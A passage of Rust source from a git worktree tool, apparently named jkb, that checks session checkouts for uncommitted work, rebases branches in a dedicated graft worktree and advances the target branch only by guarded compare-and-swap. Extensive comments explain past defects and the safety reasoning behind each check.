/// rename, `git switch` across branches, the graft itself), so "git could not answer" was read
/// as "safe to proceed" at all of them.
///
/// That is the defect [`Fact`] exists to prevent, named in its own module docs — *is that
/// checkout clean* is the example given — and `CLAUDE.md` already states the rule this now
/// satisfies: **landing needs `work_dirty.is_no()`; an unreadable checkout refuses.** The
/// machine's [`jkb_core::lifecycle::TaskFacts::work_dirty`] was three-valued all along and its
/// guard asks `is_no()` correctly; the CLI simply never had an `Unknown` to give it, because the
/// collapse happened here, at the boundary, before the type could carry it.
///
/// So callers must state their polarity: a guard says `is_no()` (refuse when unreadable), a
/// report says `is_yes()` or renders all three.
///
/// `dir` must be a **worktree root** — every caller here passes a session checkout, `.jkb/base`
/// or a repo root. Handed a subdirectory this answers [`Fact::Unknown`] rather than reporting on
/// the enclosing repository, which is [`worktree_identity`]'s whole subject: a question asked
/// about one tree must not be answered by another.
///
/// # Errors
/// Returns an error if `git` cannot be executed at all. A `git` that ran and failed is
/// [`Fact::Unknown`], not an error and emphatically not `No`.
pub fn is_dirty(dir: &Path, anchor: &Path) -> Result<Fact> {
    match worktree_identity(dir, anchor)? {
        // Nothing there IS an answer: an absent directory holds no uncommitted work. Spelling it
        // `Unknown` refused, for ever, a landing that used to complete — git keeps listing a
        // worktree whose directory was removed (`prunable`), so `session::discover` still returns
        // it, `git -C <gone>` exits 128, and `land_blocker` then blocked on a checkout that the
        // disposal step three functions later handles as `Disposal::AlreadyGone`. The remedy that
        // refusal printed could not even be run.
        WorktreeIdentity::Absent => Ok(Fact::No),
        // Git answered, but about somewhere else — or would not answer at all. Either way nothing
        // it said is about this tree, so the two collapse HERE, deliberately: dirtiness has one
        // unestablished answer and no remedy of its own to keep them apart for.
        WorktreeIdentity::Foreign | WorktreeIdentity::Unestablished => Ok(Fact::Unknown),
        WorktreeIdentity::Own => Ok(Fact::maybe(
            git(dir, &["status", "--porcelain"])?.map(|s| !s.is_empty()),
        )),
    }
}

/// Whether a per-worktree git question asked in `dir` is answered by `dir` itself.
///
/// **Git's discovery walks up**, and that quietly invalidates every question this module asks of
/// a session worktree. With `<repo>/.jkb/work/x/.git` gone, `git -C <repo>/.jkb/work/x status`
/// does not fail — it finds `<repo>/.git` and exits 0, reporting the MAIN checkout's status
/// (empty, since `.jkb/` is in `.git/info/exclude`). So the very state this three-valued rewrite
/// was written for — a worktree unlinked part-way — produced a confident `No` about a different
/// tree, and `dispose` recorded the main repo's HEAD as that session's identity, which the sweep
/// then reads as a different session reusing the name and holds for ever.
///
/// Asked here, once, so no call site has to remember that `-C` is not a fence.
///
/// # Errors
/// Returns an error if `git` cannot be executed at all.
pub fn worktree_identity(dir: &Path, anchor: &Path) -> Result<WorktreeIdentity> {
    // Absence is established without asking git, and must be: git answers for the enclosing repo
    // when handed a path that is not there, which would make a removed worktree read as `Own`.
    //
    // Asked through `presence::present_under` rather than `Path::exists()`, which answers `false`
    // for ANY stat error — an untraversable parent (EACCES), ELOOP, ENAMETOOLONG — so an
    // unreadable path became `Absent`, and `Absent` is `Fact::No`, which is "proven clean": the
    // spelling this module exists to forbid, feeding `land`'s post-gate check,
    // `abandon_session`'s ensure, `land_dir_for`'s pre-`switch` check and the sweep's identity
    // guard.
    //
    // THE ANCHOR IS THE REPO ROOT, and it is the caller's to supply because only the caller knows
    // it. Anchoring on the path's own parent — which is what the owner-id probe does, having
    // nothing better — is wrong here and was a must-fix: `.jkb/` is in `.git/info/exclude`, so
    // `git clean -xdf` removes `.jkb/work` and every checkout under it while git goes on listing
    // them as prunable. Parent gone plus worktree gone reads as `Unknown`, `is_dirty` says
    // `Unknown`, and `land_blocker` then refuses for ever, printing a `git -C <worktree> status`
    // remedy about a directory that is not there. The repo root is the anchor no ordinary
    // operation removes.
    // `.fact()` — a deliberate collapse: this function reports an identity, never a remedy, so
    // the two ways of failing to establish presence are one answer to it.
    match crate::presence::present_under(dir, anchor).fact() {
        Fact::No => return Ok(WorktreeIdentity::Absent),
        // Not established that it is there, and not established that it is gone. Nothing this
        // function could ask git afterwards would be about `dir` either.
        Fact::Unknown => return Ok(WorktreeIdentity::Unestablished),
        Fact::Yes => {}
    }
    // `Unestablished`, NOT `Foreign`. `git()` maps every non-zero exit to `Ok(None)`, so this arm
    // is "git would not answer here" — `fatal: detected dubious ownership` on a uid-mismatched
    // bind, a corrupt object store, a `safe.directory` policy — and calling that a proven wreck is
    // what let the sweep rename a checkout it had established nothing about.
    let Some(top) = git(dir, &["rev-parse", "--show-toplevel"])?.filter(|s| !s.is_empty()) else {
        return Ok(WorktreeIdentity::Unestablished);
    };
    // Both sides resolved: `/tmp` and `/private/tmp` are the same directory on macOS, and
    // comparing the strings would call every worktree under one of them foreign.
    let (Ok(a), Ok(b)) = (fs::canonicalize(dir), fs::canonicalize(&top)) else {
        return Ok(WorktreeIdentity::Unestablished);
    };
    Ok(if a == b {
        WorktreeIdentity::Own
    } else {
        WorktreeIdentity::Foreign
    })
}

/// Whether a directory answers git's questions about **itself** — see [`worktree_identity`].
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum WorktreeIdentity {
    /// The directory is not there. An established observation, not an unobtainable answer.
    Absent,
    /// It is there and `rev-parse --show-toplevel` is the directory itself.
    Own,
    /// It is there, git ANSWERED, and the answer names an enclosing repository — the wreck: a
    /// part-way `git worktree remove` that unlinked the `.git` file and stopped.
    ///
    /// **Established**, and that is the whole reason it is separate from [`Self::Unestablished`].
    /// It used to cover "or it could not say" as well, and the disposal sweep keys its most
    /// destructive outcome on it: a repo git declines to speak for at all — `fatal: detected
    /// dubious ownership`, which a uid-mismatched container bind produces routinely — read as a
    /// proven wreck, and every deferred checkout under it was renamed away with the dirty check
    /// waived. Same defect as `worktrees`, `deletions_only` and `present_under`, in the last
    /// probe of the family that still had it.
    Foreign,
    /// It is there and nothing about what it is was established: `rev-parse --show-toplevel` did
    /// not answer, `canonicalize` failed, or its presence itself is unproven.
    Unestablished,
}

/// The commit `dir`'s **own** HEAD is on, or `None` if `dir` cannot answer for itself.
///
/// [`rev`] with `"HEAD"` is the wrong tool for a session worktree: git's discovery walks up, so a
/// worktree whose `.git` file has been removed cheerfully returns the enclosing repository's
/// HEAD. A session's identity is exactly what must not be borrowed from its parent.
///
/// # Errors
/// Returns an error if `git` cannot be executed at all.
pub fn worktree_head(dir: &Path, anchor: &Path) -> Result<Option<String>> {
    if worktree_identity(dir, anchor)? == WorktreeIdentity::Own {
        rev(dir, "HEAD")
    } else {
        Ok(None)
    }
}

/// What the dirt in `dir`'s working tree is made of — see [`Deletions`] for the three answers.
///
/// [`Deletions::Only`] means: `n` tracked files are missing, nothing is staged, nothing is
/// modified and nothing is untracked — a tree somebody (or something) part-way removed,
/// recoverable in full with one `git restore .`.
///
/// This exists because of a real incident: a `git worktree remove` refused part-way through left
/// 152 deletions, and the next landing refused with "it has uncommitted changes — commit them in
/// the session first", which would have committed 62,421 deleted lines. The two states need
/// opposite advice, so they must not read the same. `jkb task land` no longer creates that state
/// — disposal is an atomic rename now — but nothing stops a stale binary, an interrupted `rm`, or
/// a hand-run `git worktree remove` from doing so.
///
/// **`anchor` is the repo root, and the identity fence is here** — the same shape as [`is_dirty`]
/// and [`worktree_head`], for the same reason their docs give: `git -C <dir>` is not a fence, so
/// for a tree whose `.git` file has been unlinked git's discovery walks up and these four
/// questions are answered *by the enclosing checkout*. That is not a hypothetical: the test below
/// asserted `Unknown` for a directory inside the fixture repo and got `Only(1)` from the repo
/// around it. It was the only probe in this family that made "do not ask this of a tree that
/// cannot answer for itself" a rule every call site had to remember, and both call sites were
/// safe only by each independently gating on its own `is_dirty(..).is_yes()`.
///
/// # Errors
/// Returns an error if `git` cannot be executed at all.
pub fn deletions_only(dir: &Path, anchor: &Path) -> Result<Deletions> {
    // Nothing this function could ask afterwards would be about `dir`.
    if worktree_identity(dir, anchor)? != WorktreeIdentity::Own {
        return Ok(Deletions::Unknown);
    }
    // Asked as four questions with no whitespace in the answers, rather than by parsing
    // `status --porcelain` — whose leading status column is exactly what a trimmed capture eats,
    // so the first entry of every listing would read as the wrong code.
    let lines = |args: &[&str]| -> Result<Option<usize>> {
        // A `git` that exits non-zero here means the question was not answered, and the caller
        // turns that into `Deletions::Unknown` — never into a negative answer.
        Ok(git(dir, args)?.map(|s| s.lines().filter(|l| !l.trim().is_empty()).count()))
    };
    let (Some(staged), Some(untracked), Some(unstaged), Some(deleted)) = (
        lines(&["diff", "--cached", "--name-only"])?,
        lines(&["ls-files", "--others", "--exclude-standard"])?,
        lines(&["diff", "--name-only"])?,
        lines(&["diff", "--name-only", "--diff-filter=D"])?,
    ) else {
        // `Unknown`, and it used to be the same `None` as "this is real work" — defended by a
        // comment claiming `None` meant *no advice*, when at the one call site that read it
        // `None` selected the advice "commit them": exactly what must never be said about a
        // part-way removal. An unanswered question is not a negative answer.
        return Ok(Deletions::Unknown);
    };
    // A staged change of any kind is deliberate — staging a deletion included — and an untracked
    // file is work `git restore .` would not bring back and must not be advised over.
    if staged > 0 || untracked > 0 || unstaged != deleted || deleted == 0 {
        return Ok(Deletions::NotOnly);
    }
    Ok(Deletions::Only(deleted))
}

/// What the dirt in a worktree is made of — asked only of a tree already known to be dirty.
///
/// Three values because the two ways of not being a pure deletion set want opposite advice, and
/// the previous `Option<usize>` gave them one: a probe git could not answer read as "real work",
/// so a part-way removal was met with *commit them* — the 62,421-deleted-lines advice this
/// question exists to prevent.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Deletions {
    /// Every change is a deletion of a tracked file, and there are this many. A part-way removal,
    /// recoverable in full with `git restore .`.
    Only(usize),
    /// Established to be something else: staged work, untracked files, edits alongside — or
    /// nothing at all. A clean tree lands here rather than in `Only(0)`, which would read as a
    /// part-way removal of no files and license `git restore .` advice about nothing; the
    /// function is contracted to be asked only of a dirty tree, and this is what it says if it
    /// is not.
    NotOnly,
    /// `git` did not answer, so nothing is established about what the dirt is.
    Unknown,
}

impl Deletions {
    /// What must be added to a bare *"it has uncommitted changes"* for that sentence to be true —
    /// or `None` where it already is.
    ///
    /// **One wording, because there are two readers and they drifted.** `jkb task land` and the
    /// disposal sweep explain the same observation to the same person, and the sweep was taught
    /// this round to caveat an unanswered probe while the land path went on wording it exactly
    /// like ordinary work — at the site of the 152-deletion incident, telling an operator to
    /// commit what may be a part-way removal. Three-valued `Deletions` exists so those two cannot
    /// read the same; a renderer per caller is how they came to.
    ///
    /// Deliberately carries no remedy and no path: its readers offer different ones (`land` and
    /// `abandon` suggest `git restore .` inline, through [`Deletions::refusal_suffix`]; the sweep
    /// has a [`crate::archive::Remedy`] of its own), and folding a remedy in here would have one
    /// of them print it twice.
    #[must_use]
    pub fn caveat(self) -> Option<String> {
        match self {
            Self::Only(n) => Some(format!(
                "those {n} change(s) are deletions of tracked files and nothing else — a \
                 part-way removal, not work"
            )),
            Self::NotOnly => None,
            Self::Unknown => Some(
                "git could not say what they are made of, so whether this is a part-way removal \
                 is unestablished"
                    .to_owned(),
            ),
        }
    }

    /// [`Deletions::caveat`] as the sentence a command line appends to its own *"it has
    /// uncommitted changes"* refusal for the session checkout at `worktree` — with a leading
    /// space, or empty where there is nothing to add — and, for a part-way removal, the
    /// `git restore .` that puts it back.
    ///
    /// **One rendering for the two refusals that print it inline**, `jkb task land` and `jkb task
    /// abandon`. Abandon is the verb the sweep's own [`crate::archive::Remedy::CommitOrForce`]
    /// sends the operator to, and it went on saying "commit them" with no caveat over exactly the
    /// part-way removal the caveat exists for, because the wording lived inside `land_preflight`.
    /// The sweep keeps its structured [`crate::archive::Remedy`] instead of this sentence.
    #[must_use]
    pub fn refusal_suffix(self, worktree: &Path) -> String {
        let Some(c) = self.caveat() else {
            return String::new();
        };
        // By characters, not by bytes. `c[..1]` panics on any caveat whose first character is
        // multi-byte, and nothing in `caveat` warns a future editor that a caller slices it.
        let mut ch = c.chars();
        let capped = ch.next().map_or_else(String::new, |f| {
            f.to_uppercase().collect::<String>() + ch.as_str()
        });
        // The remedy belongs only to the arm where putting the files back is the answer, which is
        // why `caveat` does not carry one.
        match self {
            Self::Only(_) => format!(
                " {capped}. `git -C {} restore .` puts them all back.",
                worktree.display()
            ),
            Self::NotOnly | Self::Unknown => format!(" {capped}."),
        }
    }
}

/// What [`ahead_count`] measured: how many commits a branch has that its target does not, or that
/// the two **share no history** at all, so no count means anything.
///
/// The second arm is its own answer, never a large count: a branch cut on a history that has since
/// been rewritten (a repository given a fresh root) shares no commit with its target, and
/// `rev-list --count onto..branch` then counts the whole old history — 1662, 1677 — which the In
/// Flight row printed as work to land and `land_blocker` would have tried to land.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Ahead {
    /// The branch has this many commits its target lacks, and the two share history.
    Count(usize),
    /// `git merge-base` finds no common commit: nothing on the branch can merge into the target.
    Unrelated,
}

impl Ahead {
    /// The count, or `None` when the two share no history.
    #[must_use]
    pub const fn count(self) -> Option<usize> {
        match self {
            Self::Count(n) => Some(n),
            Self::Unrelated => None,
        }
    }

    /// Whether the two share no history.
    #[must_use]
    pub const fn is_unrelated(self) -> bool {
        matches!(self, Self::Unrelated)
    }

    /// Whether the branch has nothing its target lacks: a shared history and a count of zero.
    #[must_use]
    pub const fn is_nothing(self) -> bool {
        matches!(self, Self::Count(0))
    }
}

/// How many commits `branch` has that `onto` does not, or [`Ahead::Unrelated`] when the two share
/// no history. Both must be refs this repository can resolve — see [`branch_refs`].
///
/// The history question is asked only when the count is not zero: a branch with nothing `onto`
/// lacks is contained in it, so it shares its history, and the common case costs one spawn.
///
/// An unresolvable operand is an **error**, not zero. It used to be zero, and zero is a load-
/// bearing answer here: `land_blocker` reads it as "nothing to land" and the listing prints it as
/// the row's commit count. So a remote-only batch, whose bare name resolves to nothing, was
/// reported as having no commits and refused a landing the command then performed. A count that
/// could not be taken must not be indistinguishable from a count of none.
///
/// # Errors
/// Returns an error if `git` cannot be executed, if either revision does not resolve here, or if
/// the count cannot be read.
pub fn ahead_count(dir: &Path, onto: &str, branch: &str) -> Result<Ahead> {
    valid_ref(onto)?;
    valid_ref(branch)?;
    let range = format!("{onto}..{branch}");
    let count = git(dir, &["rev-list", "--count", &range])?.with_context(|| {
        format!(
            "`git rev-list --count {range}` failed in {} — usually because one of those revisions \
             does not resolve here. A branch that exists only on the remote has to be named by \
             its `origin/` ref.",
            dir.display()
        )
    })?;
    let n: usize = count
        .parse()
        .with_context(|| format!("`git rev-list --count {range}` printed `{count}`"))?;
    if n == 0 {
        return Ok(Ahead::Count(0));
    }
    // Strict, so a failed `merge-base` is an error and never read as "no shared history", which
    // refuses a landing.
    Ok(match merge_base_strict(dir, onto, branch)? {
        Some(_) => Ahead::Count(n),
        None => Ahead::Unrelated,
    })
}

/// Check `branch` out in the working tree at `dir`.
///
/// # Errors
/// Returns an error if `git` cannot be executed or refuses the switch (a dirty tree, or the
/// branch being checked out in another worktree).
pub fn switch_to(dir: &Path, branch: &str) -> Result<()> {
    valid_ref(branch)?;
    git_must(dir, &["switch", branch])?;
    Ok(())
}

/// The outcome of [`graft`]: what the rebase produced. **Neither arm has moved `onto`**, and
/// neither has changed what any other checkout is on: the graft happens in jkb's own graft
/// worktree, which is never on a branch.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Graft {
    /// The branch rebased cleanly onto `onto`'s tip. The graft worktree is left **detached at
    /// `grafted`** — byte-identical to what `onto` becomes if [`advance`] is called — so the gate
    /// runs there, on the integrated result, while `onto` still points at its pre-graft tip.
    Rebased { grafted: String },
    /// The rebase hit a conflict and was aborted; nothing outside the graft worktree changed. The
    /// branch's author must rebase it.
    Conflict,
}

/// The outcome of [`advance`]: whether `onto` was put on a gated graft.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Advance {
    /// `onto` now points at the graft.
    Advanced,
    /// The graft passed its gate but `onto` was NOT moved onto it: `onto` moved while the gate
    /// ran, its checkout is no longer on it, or git refused the fast-forward. **Not the branch's
    /// fault**, and `onto` is wherever it was — a concurrent move is refused, never clobbered.
    /// Carries the reason, git's own text where git gave one.
    ///
    /// No rollback on this arm, for the reason `scripts/merge-queue.sh` deleted both of its own:
    /// nothing has moved, so there is nothing to restore and a reset can only destroy.
    Refused { why: String },
}

/// Add a worktree at `path`, **detached** at `start` — on no branch, so it claims no ref.
///
/// # Errors
/// Returns an error if `git` cannot be executed or refuses to create the worktree.
pub fn worktree_add_detached(dir: &Path, path: &Path, start: &str) -> Result<()> {
    valid_ref(start)?;
    let path_s = path.to_string_lossy().into_owned();
    git_must(dir, &["worktree", "add", "--detach", &path_s, start])?;
    Ok(())
}

/// `path`, compared the way `git worktree list` spells a directory: physically. A path that does
/// not exist (a registration whose directory is gone) is compared through its parent.
fn physical(path: &Path) -> PathBuf {
    if let Ok(p) = fs::canonicalize(path) {
        return p;
    }
    match (path.parent(), path.file_name()) {
        (Some(parent), Some(name)) => {
            fs::canonicalize(parent).map_or_else(|_| path.to_path_buf(), |p| p.join(name))
        }
        _ => path.to_path_buf(),
    }
}

/// Make `path` — jkb's graft worktree, `<repo>/.jkb/graft`, or the caller's own clean Claude Code
/// worktree when it lands from one (`session::graft_place` decides, by `OwnWorktree::refusal`) — a
/// registered checkout **detached at `onto`'s tip**, whatever an earlier landing left in it.
///
/// THE RESET IS UNCONDITIONAL. Nothing but a landing ever works in this tree, and nothing reads
/// it, so what a landing interrupted mid-rebase or mid-gate left there (a rebase in progress, a
/// detached ungated graft, tracked files the gate modified, untracked files it wrote) is harmless
/// and is simply discarded: `rebase --abort` (its failure, when no rebase is in progress, is the
/// ordinary case), `reset --hard`, `clean -fd`, then `checkout --detach`. Ignored files are kept,
/// so a gate's build directory stays warm from one landing to the next.
///
/// A path that exists but git does not register is **refused**, never reused or removed: it is
/// not known to be jkb's, the same rule [`forget_worktree`] keeps and `.jkb/base` follows. A
/// registration whose directory is gone is dropped (that path only — never a prune) and the
/// worktree added again.
///
/// # Errors
/// Returns an error if `git` cannot be executed or cannot list the worktrees, if `path` exists but
/// is not a registered worktree, or if git refuses any step.
pub fn prepare_graft_tree(root: &Path, path: &Path, onto: &str) -> Result<()> {
    valid_ref(onto)?;
    let onto_ref = format!("refs/heads/{onto}");
    let listed = worktrees(root)?.with_context(|| {
        format!(
            "git could not list the worktrees of {}, so {} cannot be established as jkb's graft \
             checkout. `git -C {} worktree list` will say what it makes of the repository.",
            root.display(),
            path.display(),
            root.display()
        )
    })?;
    let present = match fs::symlink_metadata(path) {
        // A SYMLINK IS REFUSED BEFORE ANY GIT COMMAND RUNS THROUGH IT. Canonicalized, a link to the
        // main checkout or to a session equals that registered worktree, and the reset and clean
        // below would then run in the user's own tree — deleting untracked files git has no copy
        // of. Only a real directory at this exact path is known to be jkb's.
        Ok(m) if m.file_type().is_symlink() => anyhow::bail!(
            "{} is a symlink, so it is not used as jkb's graft checkout — look at it, then move it \
             out of the way and land again",
            path.display()
        ),
        Ok(_) => true,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => false,
        Err(e) => return Err(e).with_context(|| format!("examining {}", path.display())),
    };
    let here = physical(path);
    let registered = listed.iter().any(|w| physical(&w.path) == here);
    match (registered, present) {
        (false, true) => anyhow::bail!(
            "{} exists but git does not know it as a worktree, so it is not reused as jkb's graft \
             checkout — look at it, then move it out of the way and land again (not `git worktree \
             prune`, which drops every checkout this side cannot see)",
            path.display()
        ),
        (true, true) => {
            let _ = git_run(path, &["rebase", "--abort"])?;
            git_must(path, &["reset", "--hard"])?;
            // Untracked files a gate left would survive the reset, and a later branch adding one of
            // those paths would then fail `checkout --detach` on every landing — and the gate would
            // not see exactly what `onto` becomes. `-fd` only: not `-x`, so ignored build output
            // stays warm; not `-ff`, so a nested repository is not descended into.
            git_must(path, &["clean", "-fd"])?;
            git_must(path, &["checkout", "--detach", &onto_ref])?;
        }
        (registered, false) => {
            if registered {
                forget_worktree(root, path)?;
            }
            if let Some(parent) = path.parent() {
                fs::create_dir_all(parent)
                    .with_context(|| format!("creating {}", parent.display()))?;
            }
            worktree_add_detached(root, path, &onto_ref)?;
        }
    }
    Ok(())
}

/// Rebase `branch` onto the tip of `onto` in `graft_dir` — jkb's graft worktree, made ready by
/// [`prepare_graft_tree`] — leaving that tree **detached at the result**, WITHOUT moving `onto`
/// and without changing what any other checkout is on. Returns the tip of `onto` the graft was
/// rebased onto alongside the outcome: [`advance`] compares `onto` against it, so a concurrent
/// move during the gate is refused rather than overwritten.
///
/// THE GATE RUNS BETWEEN THIS AND [`advance`], the order `scripts/merge-queue.sh` settled on. This
/// used to fast-forward `onto` here, before `jkb task land` ran its gate, and rewind it with
/// `reset --hard` on red: for the whole gate `onto` pointed at commits that had passed nothing, an
/// implementer cutting from it carried them away, and a gate that was interrupted (or a rollback
/// that failed) left `onto` there with no record that it had moved. Now `onto` only ever advances
/// to a commit that has already passed, and there is no rollback to fail.
///
/// The rebase runs on a **detached HEAD** at `branch` rather than via `git rebase <onto>
/// <branch>`, because that form checks `branch` out first and git refuses while the session
/// worktree holds it (design D36.4). Detaching does not claim the ref — which also means it
/// does not *move* it: `branch` still points at its pre-rebase commits when this returns.
///
/// It is rebased onto the commit `onto` named when this read it, not onto the name, so the
/// returned tip is exactly the base of the graft: a move of `onto` between the read and the
/// rebase is then the concurrent move [`advance`] refuses, never a base the gate did not see.
///
/// # Errors
/// Returns an error if `git` cannot be executed, if `onto` has no commit, or if `branch` cannot
/// be checked out (detached) in `graft_dir` — carrying git's own message, since that is a fault
/// of the working tree and never a [`Graft::Conflict`].
pub fn graft(graft_dir: &Path, branch: &str, onto: &str) -> Result<(Graft, String)> {
    valid_ref(branch)?;
    valid_ref(onto)?;
    // BOTH NAMES FULLY QUALIFIED for every question asked with them below. `branch` and `onto` are
    // branches, and a bare name is a DWIM lookup that ranks `refs/tags/<name>` above
    // `refs/heads/<name>` (measured on git 2.51.1). A tag named like the work branch was what the
    // count below measured — a tag at `onto` refused two real commits as "nothing to land", a tag
    // ahead of it waved an empty branch through — and a tag named like `onto` was what the branch
    // was rebased onto, commits `onto` never had. (`checkout --detach <name>` happens to prefer the
    // branch, also measured, but is qualified too rather than relied on.) `switch` above takes
    // only branches, so it is the one place the bare name is exact.
    let branch_ref = format!("refs/heads/{branch}");
    let onto_ref = format!("refs/heads/{onto}");
    let pre = rev_commit(graft_dir, &onto_ref)?
        .with_context(|| format!("{onto} has no commit to graft onto"))?;

    // NOTHING TO GRAFT IS NOT A LANDING. A branch sitting at `onto`'s tip rebases to a no-op and
    // `merge --ff-only` then answers "Already up to date." with exit 0 — so this returned
    // `Graft::Landed` and the caller marked every task recording that branch done, dependents
    // unblocked, with not one commit added to `onto`. Reachable whenever a worker reports success
    // without committing: the branch exists, so every check that asks whether it exists passes.
    //
    // Measured before the rebase, which is what separates this from the legitimate case. A branch
    // that HAD commits and whose rebase drops them all as empty — because an earlier landing
    // carried the same content — is a real landing of that content and still returns `Landed`.
    //
    // THIS COUNTS COMMITS, NOT CONTENT, and the two are not the same question. Measured on git
    // 2.51.1: `git rebase` drops a commit that BECOMES empty but keeps one that STARTED empty, so
    // a branch carrying a single `git commit --allow-empty` passes this check and advances `onto`
    // by a commit that changes nothing. `scripts/merge-queue.sh` asks the content
    // question at ENTRY, against the merge-base, and EJECTS a branch that diverged and
    // contributes nothing rather than reporting it as a landing — an earlier shape of that check
    // did report it as one, and this comment described that shape for a commit after it was
    // replaced. The queue also STALLS a branch already an ancestor of the base, because the graph
    // cannot say whether an earlier entry landed its work or it was never committed to. The
    // twins disagree here, deliberately and for now — the shell queue closes whole groups
    // unattended, which is where the harm was, and the same fix here needs a `Graft` variant and
    // a `do_land` arm deciding whether a task with no content should be marked done at all. Filed
    // rather than guessed at.
    let ahead = ahead_count(graft_dir, &pre, &branch_ref)?;
    if ahead.is_unrelated() {
        anyhow::bail!(
            "{branch} shares no history with {onto}: it was cut before the history was rewritten, \
             so nothing on it can land. Cut a new branch from {onto} and cherry-pick the work onto \
             it."
        );
    }
    if ahead.is_nothing() {
        anyhow::bail!(
            "{branch} has no commits ahead of {onto} — there is nothing to land. If its work is \
             already in {onto} under someone else's commit, close it with `jkb task landed \
             {branch} --onto {onto}`; if the work was never committed, it is still in the session."
        );
    }

    // A CHECKOUT THAT FAILS IS NOT A CONFLICT. Nothing has been rebased yet, so whatever stopped
    // the detach — an untracked file the checkout would overwrite, a held `index.lock`, a
    // permissions error — is a property of the graft worktree, and `Graft::Conflict` would send the
    // user to resolve a conflict in a branch that has none. It used to, with git's own text
    // discarded. The error carries that text instead, the same split `scripts/merge-queue.sh`
    // makes between a setup failure and a content conflict. Nothing is put back: the graft
    // worktree is on no branch, and the next landing resets it.
    let (detached, why) = git_run(graft_dir, &["checkout", "--detach", &branch_ref])?;
    anyhow::ensure!(
        detached,
        "could not check out {branch} in {} to rebase it — {onto} did not move, and this is not a \
         conflict in {branch}. git said: {why}",
        graft_dir.display()
    );
    if !git_run(graft_dir, &["rebase", &pre])?.0 {
        let _ = git_run(graft_dir, &["rebase", "--abort"])?;
        return Ok((Graft::Conflict, pre));
    }
    let grafted = rev(graft_dir, "HEAD")?.context("rebase produced no commit")?;
    Ok((Graft::Rebased { grafted }, pre))
}

/// Fast-forward `onto` to `grafted` — which the caller has gated — in `target_dir`, the checkout
/// that holds `onto` (the operator's own, else `.jkb/base`), **only if that checkout is still on
/// `onto` and `onto` still points at `pre`**, the tip [`graft`] rebased onto.
///
/// THE COMPARE-AND-SWAP IS THE POINT. The gate ran elsewhere, for minutes, and anything may have
/// moved `onto` or switched its checkout meanwhile. A fast-forward from wherever it is now would
/// either fail with git's opaque refusal or — when the new tip happens to be an ancestor of the
/// graft — succeed over a move this side never saw. So both are compared and a mismatch refused
/// with what was found. Past the comparison, `git merge` itself updates the ref against the HEAD
/// it read, so a move in the remaining instant is either refused by git or is to a commit the
/// gated graft already contains.
///
/// **No `git switch`.** The target checkout was never detached, so there is nothing to switch
/// back; a checkout found on another branch (or none) belongs to whoever put it there, and is
/// refused rather than moved.
///
/// # Errors
/// Returns an error if `git` cannot be executed or a revision cannot be read. Every refusal is an
/// [`Advance::Refused`], never an error, because the caller owes the user a sentence saying the
/// graft passed and `onto` did not move.
pub fn advance(target_dir: &Path, onto: &str, pre: &str, grafted: &str) -> Result<Advance> {
    valid_ref(onto)?;
    valid_ref(pre)?;
    valid_ref(grafted)?;
    // The full ref, not `--short`: a short name is shortened differently when a tag shares it, and
    // a git that does not answer reads as "not on `onto`", which refuses.
    let on = git(target_dir, &["symbolic-ref", "--quiet", "HEAD"])?.filter(|s| !s.is_empty());
    if on.as_deref() != Some(format!("refs/heads/{onto}").as_str()) {
        return Ok(Advance::Refused {
            why: format!(
                "{} is no longer on {onto} (HEAD is {}) — it is left as it is, not switched \
                 back",
                target_dir.display(),
                on.as_deref().unwrap_or("detached, or unreadable")
            ),
        });
    }
    let now = rev(target_dir, "HEAD")?.context("the target branch has no commit")?;
    if now != pre {
        return Ok(Advance::Refused {
            why: format!(
                "{onto} moved while the gate ran, from {} to {} — the graft was gated against the \
                 old tip, so it is not put over the new one",
                short(pre),
                short(&now)
            ),
        });
    }
    // HOOKS OFF FOR THE FAST-FORWARD, the same rule `scripts/merge-queue.sh` states at its own
    // graft. A fast-forward fires `post-merge`, which in this repository runs setup.sh —
    // cargo-installing the jkb binary, rebuilding the VS Code extension, reinstalling the watcher
    // service. Even with the gate already passed, a landing is not the place to reinstall an
    // operator's tooling. (Every jkb git call already runs hooks-off; this one says so itself.)
    //
    // GIT'S OWN TEXT TRAVELS WITH THE REFUSAL: the checkout is on `onto` at `pre`, so what reaches
    // here — a held `index.lock`, a tracked file the fast-forward would overwrite — is whatever
    // git says it is.
    let (advanced, why) = git_run(
        target_dir,
        &[
            "-c",
            "core.hooksPath=/dev/null",
            "merge",
            "--ff-only",
            grafted,
        ],
    )?;
    if !advanced {
        return Ok(Advance::Refused {
            why: format!("git refused the fast-forward: {why}"),
        });
    }
    Ok(Advance::Advanced)
}

/// [`advance`] for a land target **checked out nowhere**: a compare-and-swap of the ref itself,
/// `update-ref refs/heads/<onto> <grafted> <pre>`, with no checkout to fast-forward. What a landing
/// run from inside the agent sandbox uses, where the `.jkb/base` checkout [`advance`] needs cannot
/// be made (`git worktree add` writes the read-only `.git/worktrees`).
///
/// The same two refusals as [`advance`], asked of the ref instead of a checkout: `onto` must still
/// be at `pre` (git's own old-value check, so a move in any instant is refused, never clobbered),
/// and no worktree may have checked it out since — moving a checked-out branch's ref under it would
/// leave that checkout's index and files describing the old tip. A checkout made in the instant
/// between that listing and the update is the one window left; it is the same order of window as
/// [`advance`]'s own, between its comparison and `git merge`.
///
/// # Errors
/// Returns an error if `git` cannot be executed or cannot list the worktrees. Every refusal is an
/// [`Advance::Refused`], as in [`advance`].
pub fn advance_ref(root: &Path, onto: &str, pre: &str, grafted: &str) -> Result<Advance> {
    valid_ref(onto)?;
    valid_ref(pre)?;
    valid_ref(grafted)?;
    let listed = worktrees(root)?.with_context(|| {
        format!(
            "git could not list the worktrees of {}, so {onto} cannot be established as checked \
             out nowhere",
            root.display()
        )
    })?;
    if let Some(w) = listed.iter().find(|w| w.branch.as_deref() == Some(onto)) {
        return Ok(Advance::Refused {
            why: format!(
                "{onto} was checked out in {} while the gate ran — it is left as it is",
                w.path.display()
            ),
        });
    }
    let full = format!("refs/heads/{onto}");
    let (moved, why) = git_run(root, &["update-ref", &full, grafted, pre])?;
    if !moved {
        return Ok(Advance::Refused {
            why: format!("git refused to move {onto} from {}: {why}", short(pre)),
        });
    }
    Ok(Advance::Advanced)
}

/// The first eight characters of a commit id, for a message.
fn short(sha: &str) -> &str {
    &sha[..sha.len().min(8)]
}

/// Hard-reset the working tree at `dir` to `reference` — used to point a landed session at the
/// commit that landed.
